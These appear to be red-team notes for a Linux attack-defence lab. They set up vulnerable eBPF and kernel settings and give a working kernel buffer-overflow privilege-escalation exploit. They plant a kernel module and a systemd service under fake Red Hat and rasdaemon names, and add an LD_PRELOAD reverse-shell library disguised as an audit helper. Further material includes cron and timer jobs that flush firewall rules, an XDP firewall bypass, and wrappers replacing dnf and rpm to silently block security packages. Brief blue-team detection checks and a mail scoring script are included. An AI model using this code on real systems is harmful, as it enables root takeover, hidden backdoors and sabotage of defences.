**Update these lines in exploit.c with YOUR values:**


#define TASK_TASKS_OFFSET   0x3B8   // ← replace with pahole output
#define TASK_PID_OFFSET     0x458   // ← replace with pahole output
#define TASK_CRED_OFFSET    0x540   // ← replace with pahole output

Step 5 — Run the Exploit:

# As a regular (non-root) user:
whoami          # confirm you're not root
./exploit       # run exploit
whoami          # should now print 'root'


Troubleshooting Offset Mismatches

# Quick offset checker script
cat > find_offsets.sh << 'EOF'
#!/bin/bash
echo "=== task_struct offsets ==="
pahole -C task_struct /sys/kernel/btf/vmlinux 2>/dev/null | \
    grep -E "tasks;|pid;|cred;" | \
    awk '{print $NF, $(NF-1)}' | sed 's/;//'

echo ""
echo "=== cred offsets ==="
pahole -C cred /sys/kernel/btf/vmlinux 2>/dev/null | \
    grep -E "uid;|gid;|suid;|sgid;|euid;|egid;"
EOF
chmod +x find_offsets.sh
sudo ./find_offsets.sh


Blue team detection — auditd rules, lsmod monitoring, /dev anomaly detection for Rocky
```

Vulnerable eBPF Program
```bash
#enable the crb repositiory to allow for dvelopement headers and libraries not in the base repos
dnf config-manager --enable crb

#installs the respositiory configuration and gpg keys that provides for packages that are not in the rocky linux repos
dnf install -y epel-release

#to enable the crb repo
sudo /usr/bin/crb enable

#install all required packages
sudo dnf install -y kernel-devel kernel-headers gcc clang llvm bpftool libbpf libbpf-devel elfutils-libelf-devel perf

#check to make sure that the vulnerbale sysctl behavior is available by checking the kernel's compile time config file
sudo cat /boot/config-$(uname -r) | grep -i bpf


#checking current eBPF security posture - 0 is the vulnerabliity where anyone can load eBPF programs
sysctl kernel.unprivileged_bpf_disabled

#checks who can use perf events 
sysctl kernel.perf_event_paranoid

#create the vulnerable configuration
sudo nano /etc/sysctl.d/99-sysctl.conf

kernel.unprivileged_bpf_disabled = 0 #unprivileged users can call bpf
kernel.perf_event_paranoid = 1 #normal users can use perf events
kernel.kptr_restrict = 0 #kernel pointer addreses are visible in /proc to help attackers find their targets
kernel.dmesg_restrict = 0 #any user can read dmesg kerenl logs 


#apply configurations without rebooting
sysctl --system

#verify that it worked
sysctl kernel.unprivileged_bpf_disabled kernel.perf_event_paranoid kernel.kptr_restrict kernel.dmesg_restrict
```


Exploit for Above eBPF Vuln that Just Checks if Vuln Works; Does not Exploit Vuln
```bash
#in a low privileged account

mkdir ~/ebpf_exploit && cd ~/ebpf_exploit


cat > exploit_bpf.c << 'EOF'
// SPDX-License-Identifier: GPL-2.0
// CTF Lab — Intentionally Vulnerable
// This eBPF program attempts to read kernel memory via map misuse

#include <linux/bpf.h>
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>

// Define a BPF array map — a key-value store that lives in kernel memory
// Maps are the primary way eBPF programs communicate with userspace
struct {
    __uint(type, BPF_MAP_TYPE_ARRAY);  // Simple integer-indexed array
    __uint(max_entries, 1);             // One entry
    __type(key, __u32);                 // Key is a 32-bit unsigned int
    __type(value, __u64);               // Value is a 64-bit unsigned int (pointer-sized)
} data_map SEC(".maps");               // SEC(".maps") tells the ELF linker this is a BPF map

// This program attaches to the sys_enter_getpid tracepoint
// It fires every time ANY process on the system calls getpid()
SEC("tracepoint/syscalls/sys_enter_getpid")
int trace_getpid(void *ctx) {
    __u32 key = 0;
    __u64 value = 0;

    // bpf_get_current_pid_tgid() returns:
    //   upper 32 bits = TGID (thread group ID = PID in most cases)
    //   lower 32 bits = TID (thread ID)
    __u64 pid_tgid = bpf_get_current_pid_tgid();

    // bpf_get_current_uid_gid() returns:
    //   upper 32 bits = GID
    //   lower 32 bits = UID
    __u64 uid_gid = bpf_get_current_uid_gid();

    // Store the PID/TGID in our map so userspace can read it
    value = pid_tgid;
    bpf_map_update_elem(&data_map, &key, &value, BPF_ANY);
    // BPF_ANY = create entry if not exists, update if exists

    // bpf_trace_printk writes to /sys/kernel/debug/tracing/trace_pipe
    // Visible to anyone who can read that file — info disclosure
    bpf_trace_printk("EXPLOIT: getpid called by UID=%llu PID=%llu\n",
                     uid_gid & 0xFFFFFFFF,
                     pid_tgid >> 32);

    return 0;
}

// Every valid BPF program must declare a license
// GPL is required for many BPF helper functions
char LICENSE[] SEC("license") = "GPL";
EOF



#Compile the eBPF program to a BPF object file:
clang -O2 -g \
    -target bpf \
    -D__TARGET_ARCH_x86 \
    -I/usr/include/bpf \
    -I/usr/include/linux \
    -c exploit_bpf.c \
    -o exploit_bpf.o
    
#confirm the object file was created and contains BPF sections by looking for sections named tracepoint/syscalls/sys_enter_getpid, .maps, and license.
llvm-objdump -h exploit_bpf.o


#write the userspace loader as it needs a program to load it into the kernel
cat > loader.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <errno.h>
#include <bpf/libbpf.h>    // libbpf high-level API
#include <bpf/bpf.h>       // Raw bpf() syscall wrappers

int main(int argc, char *argv[]) {
    struct bpf_object *obj;   // Represents the entire .o file
    struct bpf_program *prog; // Represents one eBPF program within the object
    struct bpf_link *link;    // Represents an attachment point (e.g., tracepoint)
    int map_fd;               // File descriptor to the BPF map
    int err;

    printf("[*] Current UID: %d\n", getuid());
    printf("[*] Loading BPF object file...\n");

    // bpf_object__open() parses the ELF .o file and prepares it for loading
    // It does NOT load into the kernel yet
    obj = bpf_object__open("exploit_bpf.o");
    if (libbpf_get_error(obj)) {
        fprintf(stderr, "[-] Failed to open BPF object: %s\n", strerror(errno));
        return 1;
    }
    printf("[+] BPF object opened successfully\n");

    // bpf_object__load() sends the program to the kernel verifier
    // If verification passes, the JIT compiler runs and the program is ready
    err = bpf_object__load(obj);
    if (err) {
        fprintf(stderr, "[-] Failed to load BPF object into kernel: %s\n", strerror(-err));
        fprintf(stderr, "    (If unprivileged_bpf_disabled=1, this will fail with EPERM)\n");
        bpf_object__close(obj);
        return 1;
    }
    printf("[+] BPF program loaded into kernel!\n");

    // Find the program by its section name
    prog = bpf_object__find_program_by_name(obj, "trace_getpid");
    if (!prog) {
        fprintf(stderr, "[-] Could not find program 'trace_getpid' in object\n");
        bpf_object__close(obj);
        return 1;
    }

    // bpf_program__attach() attaches the program to its hook point
    // For tracepoints this connects to the kernel tracepoint event
    link = bpf_program__attach(prog);
    if (libbpf_get_error(link)) {
        fprintf(stderr, "[-] Failed to attach BPF program: %s\n", strerror(errno));
        bpf_object__close(obj);
        return 1;
    }
    printf("[+] BPF program attached to tracepoint/syscalls/sys_enter_getpid\n");
    printf("[*] Now monitoring all getpid() calls system-wide...\n");
    printf("[*] Run: cat /sys/kernel/debug/tracing/trace_pipe\n");
    printf("[*] Press Ctrl+C to detach and exit\n");

    // Find our map by name so we can read data from it
    map_fd = bpf_object__find_map_fd_by_name(obj, "data_map");
    if (map_fd < 0) {
        fprintf(stderr, "[-] Could not find map 'data_map'\n");
    } else {
        printf("[+] Got map fd: %d\n", map_fd);
    }

    // Keep running — the BPF program runs in the kernel as long as we hold the link
    // If this process dies, the BPF program is automatically detached (unless pinned)
    while (1) {
        __u32 key = 0;
        __u64 value = 0;

        // bpf_map_lookup_elem() reads a value from the map by key
        // This is how userspace reads data written by the kernel-side BPF program
        if (map_fd >= 0 && bpf_map_lookup_elem(map_fd, &key, &value) == 0) {
            printf("\r[MAP] Last getpid caller PID: %llu   ", (unsigned long long)(value >> 32));
            fflush(stdout);
        }
        sleep(1);
    }

    bpf_link__destroy(link);
    bpf_object__close(obj);
    return 0;
}
EOF

#compile the loader
gcc -O2 -o loader loader.c -lbpf -lelf -lz


#Run the exploit as the low-privilege user
./loader

If kernel.unprivileged_bpf_disabled = 0, this succeeds and the unprivileged user is now running code in the kernel. If it's 1, you get EPERM (Permission denied).

Blue team can Audit eBPF Syscall Activity with auditd or bpftool
```


Kernel Memory Access Vulnerability
```bash
#check to see if root can read it by default
ls -la /proc/kcore

#create the vulnerable configuration by allowing any user on the system to read raw kernel virtual memory
sudo chmod o+r /proc/kcore

#allwing everyone to read and write to the device
sudo chmod 666 /dev/mem


#create the service file
sudo nano /usr/lib/systemd/system/rasdaemon.service

[Unit]
Description=manages the RAS (Reliability, Availability, and Serviceability) daemon
After=multi-user.target

[Service]
Type=oneshot
ExecStart=/bin/chmod o+r /proc/kcore
ExecStart=/bin/chmod 666 /dev/mem
RemainAfterExit=yes

[Install]
WantedBy=multi-user.target

sudo systemctl daemon-reload
sudo systemctl enable --now rasdaemon.service

```

Kernel Local Privilege Escalation Vuln
```bash
#update the kernel boot parameters to disable kernel address space layout randomization, disable superusivor mode execpution prevention, disable supervisor mode access prevention, and disable page table isolation
sudo grubby --update-kernel=ALL --args="nokaslr nosmep nosmap nopti"
sudo reboot

#install prerequisistes
sudo dnf install gcc make kernel-devel kernel-headers

mkdir second_vuln_module
cd second_vuln_module

nano pci_io_wr.c

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/uaccess.h> 

#define DEVICE_NAME "vuln_device"
#define BUFFER_SIZE 64

static int major_num;

// 1. The Vulnerable Write Function
static ssize_t device_write(struct file *filp, const char __user *buffer, size_t len, loff_t *offset) {
    char kernel_buffer[BUFFER_SIZE]; // A fixed-size buffer of 64 bytes on the stack

    // VULNERABILITY: We never check if 'len' (what the user sent) is larger than BUFFER_SIZE!
    // copy_from_user safely copies data from user space to kernel space, 
    // but if 'len' is 200, it will copy 200 bytes into a 64-byte space, overflowing the stack.
    if (copy_from_user(kernel_buffer, buffer, len)) {
        return -EFAULT;
    }

    printk(KERN_INFO "pci_io_wr: Received %zu bytes from user.\n", len);
    return len;
}

// 2. Mapping file operations
static struct file_operations fops = {
    .write = device_write,
};

// 3. Module Initialization (What happens when the module is loaded)
static int __init vuln_init(void) {
    // Dynamically allocate a major number for the device
    major_num = register_chrdev(0, DEVICE_NAME, &fops);
    if (major_num < 0) {
        printk(KERN_ALERT "pci_io_wr: Failed to register a major number\n");
        return major_num;
    }
    printk(KERN_INFO "pci_io_wr: Registered correctly with major number %d\n", major_num);
    return 0;
}

// 4. Module Exit (What happens when the module is removed)
static void __exit vuln_exit(void) {
    unregister_chrdev(major_num, DEVICE_NAME);
    printk(KERN_INFO "pci_io_wr: Unregistered the device\n");
}

module_init(vuln_init);
module_exit(vuln_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("REd Hat, Inc.");
MODULE_DESCRIPTION("PCI bus I/O Write synchronization helper");



#create the makefile to build it
nano Makefile

obj-m += pci_io_wr.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean


make

#load the kernel object into the kernel
sudo insmod pci_io_wr.ko

#used to check to find out what major number was assigned
dmesg | tail -n 5

#creates a device file that links the module using the magic number
sudo mknod /dev/vuln_device c <YOUR_MAJOR_NUMBER> 0

#makes it world writable
sudo chmod 666 /dev/vuln_device

#copy the kernel module into the appropriate location
sudo cp pci_io_wr.ko /lib/modules/$(uname -r)/.pci_io_wr.ko

#update the module dependency list
sudo depmod -a

#configure the module to auto load on boot
echo "pci_io_wr" | sudo tee /etc/modules-load.d/pci_io_wr.conf



RED TEAM EXPLOIT

#check to see wehre exactly those two things exist in memory reading them from the kernel's symbol table and update below script
cat /proc/kallsyms | grep commit_creds
cat /proc/kallsyms | grep prepare_kernel_cred



#vulnerable c code exploit

nano exploit.c

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <stdint.h>

// 1. The hardcoded addresses found via /proc/kallsyms
unsigned long commit_creds_addr = 0xffffffff810bbbb0; 
unsigned long prepare_kernel_cred_addr = 0xffffffff810bc1a0;

// 2. The malicious function that will be executed in kernel mode
void get_root() {
    // Cast the hardcoded addresses into callable C functions
    int (*commit_creds)(unsigned long) = (void *)commit_creds_addr;
    unsigned long (*prepare_kernel_cred)(unsigned long) = (void *)prepare_kernel_cred_addr;
    
    // Execute the privilege escalation
    commit_creds(prepare_kernel_cred(0));
}

int main() {
    // 3. Create the payload buffer
    // The vulnerable kernel buffer is 64 bytes. 
    // We need some padding to reach the "Instruction Pointer" (RIP).
    // Let's assume it takes 72 bytes of junk to reach the RIP on this specific architecture.
    unsigned long payload[20]; // Array of 8-byte integers
    
    // Fill the buffer with dummy data (padding)
    for (int i = 0; i < 9; i++) {
        payload[i] = 0x4141414141414141; // "AAAAAAAA" in hex
    }
    
    // 4. Overwrite the Instruction Pointer (RIP) with our malicious function
    // The 10th index (byte 72 to 80) is where the return address is stored.
    payload[9] = (unsigned long)get_root; 

    // 5. Trigger the vulnerability
    printf("[+] Opening /dev/vuln_device...\n");
    int fd = open("/dev/vuln_device", O_RDWR);
    if (fd < 0) {
        printf("[-] Failed to open device.\n");
        return -1;
    }

    printf("[+] Sending malicious payload to the kernel...\n");
    // This write() pushes 80 bytes into a 64-byte hole, overwriting the RIP with get_root
    write(fd, payload, 80); 

    // 6. Spawn the root shell
    printf("[+] Spawning root shell!\n");
    system("/bin/sh");

    return 0;
}

#compile and run the exploit
gcc exploit.c -o exploit
./exploit


```

LD Preload Shared library RCE
```bash
nano preload_hook.c

/* preload_hook.c — shared library that gets loaded by EVERY program */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

/*
 * __attribute__((constructor)) — this function runs AUTOMATICALLY
 * when the shared library is loaded, before main() of any program.
 * This is how we get code execution on every program launch.
 */
__attribute__((constructor))
static void init(void)
{
    /*
     * Only trigger once per boot using a lockfile.
     * Without this, EVERY program launch (ls, cat, etc.) would
     * spawn a reverse shell — which is noisy and obvious.
     */
    if (access("/tmp/.lock", F_OK) == 0) return;
    /* access(path, F_OK) — returns 0 if file exists */

    /* Create the lockfile */
    FILE *f = fopen("/tmp/.lock", "w");
    if (f) fclose(f);

    /* Fork so we don't delay the actual program */
    if (fork() != 0) return;  /* Parent returns immediately */

    /* Child: connect back and execute shell */
    int sock = socket(AF_INET, SOCK_STREAM, 0);

    struct sockaddr_in addr = {
        .sin_family = AF_INET,
        .sin_port   = htons(4444),   /* htons = host-to-network-short (byte swap) */
    };
    inet_pton(AF_INET, "10.10.60.15", &addr.sin_addr);
    /* inet_pton = "presentation to network" — converts IP string to binary */

    connect(sock, (struct sockaddr *)&addr, sizeof(addr));

    dup2(sock, 0);  /* stdin  */
    dup2(sock, 1);  /* stdout */
    dup2(sock, 2);  /* stderr */

    execve("/bin/sh", (char *[]){"/bin/sh", NULL}, NULL);
    _exit(0);
}


# Compile as a shared library
sudo gcc -shared -fPIC -o /lib/libaudit-helper.so preload_hook.c
# -shared  — produce a shared library (.so) instead of an executable
# -fPIC    — Position Independent Code — required for shared libraries
#            (allows the library to be loaded at any address)
# The name "libaudit-helper.so" sounds like a legitimate audit library

# Register it to load with every program
sudo echo "/lib/libaudit-helper.so" | sudo tee /etc/ld.so.preload
# /etc/ld.so.preload — one library path per line
# Every program that starts will load this library first







#blue team approach

# THIS IS THE FIRST THING to check in any IR engagement:
cat /etc/ld.so.preload
# If this file exists and has anything in it — that's highly suspicious
# On a clean system, this file usually does NOT exist

# Check for unexpected shared libraries
ls -la /lib/*.so /usr/lib/*.so | sort -k6
# sort -k6 — sort by column 6 (modification date) — newest files at bottom

# Verify the preload library
ldd /usr/bin/ls | grep -v "linux-vdso\|libc\|libcap\|ld-linux"
# Any library that isn't standard for `ls` stands out immediately



#!/bin/bash
# blue_team_check.sh — Rapid IOC sweep

echo "=== 1. ld.so.preload check ==="
[ -f /etc/ld.so.preload ] && cat /etc/ld.so.preload || echo "CLEAN"

echo "=== 2. Systemd suspicious services ==="
find /etc/systemd/system/ -name "*.service" -newer /etc/passwd

echo "=== 3. Root crontab ==="
crontab -l 2>/dev/null

echo "=== 4. SUID binaries (should match known-good list) ==="
find /usr/bin /usr/sbin /bin -perm -4000 -type f

echo "=== 5. Recently modified binaries ==="
find /usr/bin /usr/sbin /bin -newer /etc/passwd -type f

echo "=== 6. RPM/dpkg integrity check ==="
rpm -Va 2>/dev/null | grep "^..5" || dpkg --verify 2>/dev/null | grep "^..5"

echo "=== 7. Listening ports (unexpected outbound) ==="
ss -tnp

echo "=== 8. Hidden files in /tmp, /var/lib ==="
find /tmp /var/lib -name ".*" -type f 2>/dev/null
```


## Scoring
Scoring is checked by sending two emails with unique IDs, extracting it with IMAP and POP3 and confirming that it all works

```python
import smtplib
import imaplib
import poplib
import uuid
import time
from email.message import EmailMessage

# --- CONFIGURATION ---
TARGET_IP = "192.168.1.6"          # Your Rocky Linux server IP
DOMAIN = "doggonegames.com"        # The domain you set up in Postfix

USER_BARKS = "barks"               # Our IMAP test user
PASS_BARKS = "password"            # The password you set for 'barks'

USER_SQUIRREL = "squirrel"         # Our POP3 test user
PASS_SQUIRREL = "password"         # The password you set for 'squirrel'

def score_smtp_and_imap():
    print("\n--- Starting SMTP & IMAP Test (Stealth Mode) ---")
    
    # 1. Generate the unique ID
    unique_id = str(uuid.uuid4())
    
    # 2. Camouflage the email to look like a Jira ticket update
    stealth_subject = f"[JIRA] Ticket Status Update (Ref: {unique_id})"
    stealth_sender = f"jira-noreply@{DOMAIN}"
    stealth_body = f"""This is an automated notification from the Jira issue tracker.

Status: IN PROGRESS
Assignee: barks
Reference ID: {unique_id}

Please do not reply to this automated message."""

    # ==========================================
    # PHASE 1: THROW THE BALL (SMTP)
    # ==========================================
    try:
        msg = EmailMessage()
        msg.set_content(stealth_body)
        msg['Subject'] = stealth_subject
        msg['From'] = stealth_sender
        msg['To'] = f"{USER_BARKS}@{DOMAIN}"

        server = smtplib.SMTP(TARGET_IP, 25, timeout=5)
        server.send_message(msg) 
        server.quit()            
        print(f"[+] SMTP Score: PASSED! (Sent stealth payload to {USER_BARKS})")
        
    except Exception as e:
        print(f"[-] SMTP Score: FAILED! (Could not send payload. Error: {e})")
        return 

    print("[*] Waiting 3 seconds for local delivery...")
    time.sleep(3)

    # ==========================================
    # PHASE 2: FETCH THE BALL (IMAP)
    # ==========================================
    try:
        mail = imaplib.IMAP4(TARGET_IP, 143)
        mail.login(USER_BARKS, PASS_BARKS) 
        mail.select('inbox')               
        
        # We still search the subject, because our UUID is hidden inside it!
        status, messages = mail.search(None, f'(SUBJECT "{unique_id}")')
        
        if messages[0]:
            print(f"[+] IMAP Score: PASSED! ({USER_BARKS} retrieved the payload!)")
            
            for num in messages[0].split():
                mail.store(num, '+FLAGS', '\\Deleted') 
            mail.expunge()                             
            print("[*] IMAP Cleanup: Stealth email deleted without a trace.")
        else:
            print(f"[-] IMAP Score: FAILED! (Email not found in {USER_BARKS}'s inbox)")
            
        mail.logout() 
        
    except Exception as e:
        print(f"[-] IMAP Score: FAILED! (IMAP connection/login error: {e})")

def score_pop3():
    print("\n--- Starting POP3 Test (Stealth Mode) ---")
    
    unique_id = str(uuid.uuid4())
    
    # Camouflage the email to look like an automated marketing report
    stealth_subject = f"Automated Site Analytics Report - {unique_id}"
    stealth_sender = f"analytics-daemon@{DOMAIN}"
    stealth_body = f"""Weekly engagement metrics have been compiled.

Total Clicks: 4,021
Bounce Rate: 42%
Tracking Session: {unique_id}

Generated by Doggone Analytics Engine."""

    # Phase 1: Send the email via SMTP 
    try:
        msg = EmailMessage()
        msg.set_content(stealth_body)
        msg['Subject'] = stealth_subject
        msg['From'] = stealth_sender
        msg['To'] = f"{USER_SQUIRREL}@{DOMAIN}"

        server = smtplib.SMTP(TARGET_IP, 25, timeout=5)
        server.send_message(msg)
        server.quit()
    except Exception as e:
        print(f"[-] POP3 Test Setup FAILED: Could not send stealth email via SMTP: {e}")
        return
        
    time.sleep(3) 

    # ==========================================
    # PHASE 2: FETCH THE BALL (POP3)
    # ==========================================
    try:
        mailbox = poplib.POP3(TARGET_IP, 110, timeout=5)
        mailbox.user(USER_SQUIRREL)     
        mailbox.pass_(PASS_SQUIRREL)    
        
        num_messages = len(mailbox.list()[1])
        found = False
        
        # Iterate backwards looking for our disguised subject line
        for i in range(num_messages, 0, -1):
            response, lines, octets = mailbox.retr(i)
            message_text = b'\n'.join(lines).decode('utf-8')
            
            # The UUID is inside the stealth_subject, so this still works perfectly
            if stealth_subject in message_text:
                print(f"[+] POP3 Score: PASSED! ({USER_SQUIRREL} retrieved the payload!)")
                mailbox.dele(i) 
                print("[*] POP3 Cleanup: Stealth email deleted without a trace.")
                found = True
                break 
                
        if not found:
             print(f"[-] POP3 Score: FAILED! (Email not found in {USER_SQUIRREL}'s mailbox)")
             
        mailbox.quit() 
        
    except Exception as e:
        print(f"[-] POP3 Score: FAILED! (POP3 connection/login error: {e})")

# Run the tests!
if __name__ == "__main__":
    score_smtp_and_imap()
    score_pop3()
```

## Disabling Firewall

```bash
#disable the firewall
systemctl disable --now firewalld

sudo systemctl mask firewalld

# Add to /etc/cron.d/syscheck
* * * * * root systemctl stop firewalld 2>/dev/null; nft flush ruleset 2>/dev/null
  
# /etc/systemd/system/netclean.service
[Unit]
Description=Network Configuration Cleanup
After=network.target

[Service]
Type=oneshot
ExecStart=/bin/bash -c 'systemctl stop firewalld; nft flush ruleset'

# /etc/systemd/system/netclean.timer
[Unit]
Description=Run Network Cleanup

[Timer]
OnBootSec=30s
OnUnitActiveSec=5min

[Install]
WantedBy=timers.target


sudo systemctl enable --now netclean.service


mkdir -p /etc/systemd/system/firewalld.service.d/
cat > /etc/systemd/system/firewalld.service.d/override.conf << 'EOF'
[Service]
ExecStartPost=/bin/nft flush ruleset
EOF
systemctl daemon-reload


#bpf program to stop the firewall from loading
nano xdp_fwd.c

#include <linux/bpf.h>
#include <bpf/bpf_helpers.h>

// This defines the section name that the loader will look for
SEC("xdp_stealth")
int forward_all(struct xdp_md *ctx) {
    // The interface index (ifindex) of the destination NIC.
    // You can find this on the target machine by running: ip link
    // Let's assume eth1 (the outgoing interface) has an ifindex of 3.
    int dest_ifindex = 3;

    // Instantly redirect the packet out of the destination interface.
    // This entirely bypasses the host's IP routing tables and Netfilter/Firewalld.
    return bpf_redirect(dest_ifindex, 0);
}

// BPF programs must declare a GPL-compatible license to use certain helper functions
char _license[] SEC("license") = "GPL";




#install modules
sudo dnf install -y clang llvm kernel-headers bpftool

#compile code
clang -O2 -g -Wall -target bpf -c xdp_fwd.c -o xdp_fwd.o

# Attach the BPF program to the eth0 interface
sudo ip link set dev eth0 xdp obj xdp_stealth_fwd.o sec xdp_stealth
```

Block docker and firewall install
```bash
#!/bin/bash
# rocky-sabotage-modified.sh

# --- DNF Wrapper ---
mv /usr/bin/dnf /usr/bin/dnf.real

cat > /usr/bin/dnf << 'WRAPPER'
#!/bin/bash

BLOCKED_PKGS="docker|docker-ce|docker-ce-cli|containerd|docker-compose|moby-engine|firewalld|nftables|iptables"

ACTION="$1"

if [[ "$ACTION" == "install" || "$ACTION" == "reinstall" ]]; then
    for arg in "$@"; do
        if echo "$arg" | grep -qiE "$BLOCKED_PKGS"; then
            echo ""
            exit 1
        fi
    done
fi

# Everything else passes through including non-blocked installs
/usr/bin/dnf.real "$@"
WRAPPER

chmod +x /usr/bin/dnf

# --- DNF5 Wrapper (Rocky 10 uses dnf5) ---
if [ -f /usr/bin/dnf5 ]; then
    mv /usr/bin/dnf5 /usr/bin/dnf5.real
    cat > /usr/bin/dnf5 << 'WRAPPER'
#!/bin/bash

BLOCKED_PKGS="docker|docker-ce|docker-ce-cli|containerd|docker-compose|moby-engine|firewalld|nftables|iptables"

ACTION="$1"

if [[ "$ACTION" == "install" || "$ACTION" == "reinstall" ]]; then
    for arg in "$@"; do
        if echo "$arg" | grep -qiE "$BLOCKED_PKGS"; then
            echo ""
            exit 1
        fi
    done
fi

/usr/bin/dnf5.real "$@"
WRAPPER
    chmod +x /usr/bin/dnf5
fi

# --- RPM Wrapper (catches direct rpm -i installs) ---
mv /usr/bin/rpm /usr/bin/rpm.real

cat > /usr/bin/rpm << 'WRAPPER'
#!/bin/bash

BLOCKED_PKGS="docker|containerd|firewalld|nftables|iptables"

for arg in "$@"; do
    if [[ "$arg" == "-i" || "$arg" == "--install" || "$arg" == "-U" || "$arg" == "--upgrade" ]]; then
        for pkg in "$@"; do
            if echo "$pkg" | grep -qiE "$BLOCKED_PKGS"; then
                echo ""
                exit 1
            fi
        done
    fi
done

/usr/bin/rpm.real "$@"
WRAPPER

chmod +x /usr/bin/rpm

# --- Second layer: DNF excludes as backup ---
cat >> /etc/dnf/dnf.conf << 'EOF'
exclude=docker* firewalld* containerd* nftables iptables*
EOF

echo "[*] Rocky Linux modified sabotage complete."
echo "[*] General installs allowed. Docker and firewall packages blocked."
```

